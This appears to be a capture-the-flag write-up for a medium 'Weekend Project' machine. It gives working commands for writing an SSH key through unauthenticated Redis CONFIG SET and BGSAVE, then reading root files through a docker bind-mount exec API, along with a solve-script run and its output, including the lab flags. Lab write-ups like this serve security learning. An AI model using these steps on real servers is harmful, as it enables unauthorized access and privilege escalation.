# Weekend Project (User + Root)

**Category:** Machines · **Difficulty:** Medium · **Author:** fr1d4y

> A startup built this box at a hackathon to speed up its app. The demo went well, the box went to production as-is, and nobody has logged into it since. Its owners now want to know what an outsider on the network could do with it.

Ports: **6379** Redis 7 (no auth), **8222** management API (gauge `/hmi/code.png`, flags). User and Root are **separate labs**: Root starts fresh, so redo the foothold there. Flag delivery is described in the handout `brief.txt`.

## Bug chain
| Part | Bug | Class |
|---|---|---|
| User | Unauthenticated Redis `CONFIG SET dir/dbfilename` + `SAVE` writes your data to any file → `authorized_keys` | Exposed Redis file write |
| Root | The service user is in the `docker` group → `docker run -v /:/mnt` reads the host | Docker-group privilege escalation |

## Step by step
**User**
1. `nmap -sV -p- T` → 6379 redis, 8222 http. `redis-cli -h T INFO server` → no auth.
2. Read the 4-digit session code off `http://T:8222/hmi/code.png`.
3. `ssh-keygen -t ed25519 -f k -N ''`
4. Write the key with Redis:
   ```
   redis-cli -h T CONFIG SET dir /home/redis/.ssh
   redis-cli -h T CONFIG SET dbfilename authorized_keys
   redis-cli -h T SET x "$(printf '\n%s\n' "$(cat k.pub)")"
   redis-cli -h T BGSAVE
   ```
5. "Log in" through the API with the code and the same key:
   `curl "http://T:8222/api/session?code=NNNN&pubkey=<urlencoded k.pub>"` → `{"flag": user.txt, "session": "<token>"}`.

**Root** (in the Root lab: redo 2–5 for a session there)
6. `POST http://T:8222/api/docker/exec` with `X-Session: <token>` and `{"image":"alpine","bind":"/:/mnt","cmd":"cat /mnt/root/root.txt"}` → `output` is root.txt.

## One-command PoC (while connected to the lab VPN)
```
python3 solve.py https://<instance>.euN.ctf.bracken.sh --code NNNN
```
In the User lab it prints user.txt; in the Root lab, root.txt. (Running the root step in the User lab prints "wrong instance: this is the USER lab…".)

Tested runs:
```
[*] target 10.13.2.10
[*] Writing authorized_keys via Redis CONFIG SET + BGSAVE ...
    OK
    OK
    OK
    OK
[*] Fetching user flag ...
[+] user.txt: OVERPASS{local_datakeeper_user_0bb06f}
[*] Docker bind-mount escape → root flag ...
[+] root.txt: wrong instance: this is the USER lab. Start the Root challenge's own instance and repeat the chain there to get your root.txt flag.
[+] flag: OVERPASS{local_datakeeper_user_0bb06f}
```
```
[*] target 10.13.3.10
[*] Writing authorized_keys via Redis CONFIG SET + BGSAVE ...
    OK
    OK
    OK
    OK
[*] Fetching user flag ...
[+] user.txt: wrong instance: this is the ROOT lab. Your user.txt flag comes from the User challenge's instance.
[*] Docker bind-mount escape → root flag ...
[+] root.txt: OVERPASS{local_datakeeper_root_7da5d1}
[+] flag: OVERPASS{local_datakeeper_root_7da5d1}
```

## API answers
| Answer | Meaning |
|---|---|
| `401 wrong session code` | gauge misread (Reset lab = new code) |
| `403 authorized_keys not written yet` | `dbfilename` isn't `authorized_keys` or no `BGSAVE` |
| `403 pubkey not found` | the key sent differs from the saved one |
| slow replies | faster than 1 request / 200 ms → rate limiter |

## What a solve leaves
The team's public key (with its `user@host` comment) in the virtual `/home/redis/.ssh/authorized_keys`; `/api/session` and `/api/docker/exec` calls.
